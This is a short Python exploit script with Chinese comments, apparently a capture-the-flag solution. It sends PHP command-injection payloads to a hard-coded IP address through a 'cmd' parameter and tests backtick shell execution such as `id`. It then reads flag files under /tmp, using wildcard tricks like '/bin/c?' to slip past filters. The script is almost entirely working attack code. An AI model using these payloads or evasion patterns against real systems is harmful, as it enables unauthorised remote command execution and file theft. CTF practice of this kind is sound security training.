import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def run(label, php):
    url=T+"?cmd="+urllib.parse.quote(php, safe="")
    b=urllib.request.urlopen(url, timeout=25).read()
    net=b[80:]            # 去掉固定 80 字节源码前缀
    print(f"[{label:34}] net={net[:120]!r}")

print("--- 1) 尾部 > 的影响 ---")
run("`id`",        "`id`")
run("`id`>",       "`id`>")
run("`id`?",       "`id`?")
run("`id`0?>X",    "`id`0?>X")
run("echo `id`?",  "echo `id`?")
run("echo `id`0?>X", "echo `id`0?>X")
print("--- 2) 你那条的净输出到底在哪 ---")
run("echo `tac /tmp/f*`>", "echo `tac /tmp/f*`>")
run("`tac /tmp/f*`0?>X",   "`tac /tmp/f*`0?>X")
run("echo `tac /tmp/f*`0?>X","echo `tac /tmp/f*`0?>X")
print("--- 3) 用反引号读旗的最小写法 ---")
run("`/bin/c? /tmp/f*`0?>X", "`/bin/c? /tmp/f*`0?>X")
run("`od /tmp/f*`0?>X",      "`od /tmp/f*`0?>X")
